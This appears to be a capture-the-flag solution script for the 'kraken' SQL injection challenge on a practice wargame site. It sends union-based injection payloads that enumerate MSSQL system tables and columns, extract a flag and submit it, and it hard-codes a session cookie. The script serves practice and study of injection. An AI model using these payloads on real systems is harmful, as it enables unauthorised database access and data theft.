import requests
import re

url = "https://los.rubiya.kr/chall/kraken_647f3513b94339a4c59cf6f9074d0f92.php"

def req(id, pw=''):
    res = requests.get(url, params={
        'id': id,
        'pw': pw
    }, cookies={'PHPSESSID': 'raf4svd9bun5g2r0sr3r9fh23v'})

    return res.text

def leak(payload):
    resp = req(f"' union select {payload}--")

    try:
        return re.findall(r'<h2>(.+)</h2>', resp)[0]
    except:
        return resp

flag_table = leak("name from sys.tables")
flag_column = leak(f"name FROM syscolumns WHERE id = (SELECT id FROM sysobjects WHERE name = '{flag_table}')")

flag = leak(f'wrongflag from {flag_table}')

resp = req('', flag)

if "clear" in resp.lower():
    print("> Success")